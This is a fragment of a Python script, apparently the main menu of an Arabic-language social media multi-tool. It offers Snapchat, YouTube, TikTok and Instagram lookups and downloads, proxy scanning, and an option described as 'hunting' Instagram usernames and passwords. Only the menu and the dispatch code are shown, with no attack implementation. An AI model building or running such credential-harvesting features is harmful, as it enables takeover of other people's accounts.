def A11rAs(): single_proxy_check()
def A12rAs(): file_proxy_check()

aras1.arasTik()
print(f"""
{G10}[{G5}1{G10}] {G12}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐈𝐧𝐟𝐨       {G10}( معلومات سناب شات )
{G10}[{G5}2{G10}] {G12}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐒𝐭𝐨𝐫𝐲     {G10}( تحميل قصة سناب )
{G10}[{G5}3{G10}] {G12}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐓𝐨 𝐓𝐞𝐥𝐞   {G10}( ارسال معلومات سناب للتيليجرام )
- - - - - - - - - - - - - -
{G10}[{G5}4{G10}] {G12}𝐘𝐨𝐮𝐓𝐮𝐛𝐞 𝐈𝐧𝐟𝐨       {G10}( معلومات يوتيوب)
{G10}[{G5}5{G10}] {G12}𝐘𝐨𝐮𝐓𝐮𝐛𝐞 𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝   {G10}( تحميل مقطع يوتيوب)
- - - - - - - - - - - - - -
{G10}[{G5}6{G10}] {G12}𝐓𝐢𝐤𝐓𝐨𝐤 𝐈𝐧𝐟𝐨       {G10}( معلومات تيك توك )
{G10}[{G5}7{G10}] {G12}𝐓𝐢𝐤𝐓𝐨𝐤 𝐃𝐨𝐰𝐧𝐥𝐨𝐚𝐝   {G10}( تحميل مقاطع تيك بدون علامة مائية )
- - - - - - - - - - - - - -
{G10}[{G5}8{G10}] {G12}𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 𝐈𝐧𝐟𝐨   {G10}( معلومات انستا )
{G10}[{G5}9{G10}] {G12}𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 𝐔𝐬𝐞𝐫-𝐏𝐚𝐬𝐬 {G10}( صيد انستا يوزر باس )
- - - - - - - - - - - - - -
{G10}[{G5}10{G10}] {G12}𝐏𝐫𝐨𝐱𝐲 𝐒𝐜𝐚𝐧𝐧𝐞𝐫   {G10}( صيد بروكسيات )
{G10}[{G5}11{G10}] {G12}𝐒𝐢𝐧𝐠𝐥𝐞 𝐏𝐫𝐨𝐱𝐲   {G10}( فحص بروكسي واحد )
{G10}[{G5}12{G10}] {G12}𝐅𝐢𝐥𝐞 𝐏𝐫𝐨𝐱𝐲     {G10}( فحص بروكسيات من ملف )
- - - - - - - - - - - - - -
الـمـبـرمـج : اراس ¦ ArAs ¦ @W4_M4
""")

ARASCH = input(f' {G6}({G6}•{G6}) {G6}𝐂𝐡𝐨𝐨𝐬𝐞{G6}:   ' + str(G5)).strip()

if ARASCH == '1':
    A1rAs()
elif ARASCH == '2':
    A2rAs()
elif ARASCH == '3':
    A3rAs()
elif ARASCH == '4':
    A4rAs()
elif ARASCH == '5':
    A5rAs()
elif ARASCH == '6':
    A6rAs()
elif ARASCH == '7':
    A7rAs()
elif ARASCH == '8':
    A8rAs()
elif ARASCH == '9':
    A9rAs()
elif ARASCH == '10':
    A10rAs()
elif ARASCH == '11':
    A11rAs()
elif ARASCH == '12':
    A12rAs()
else:
    time.sleep(2)
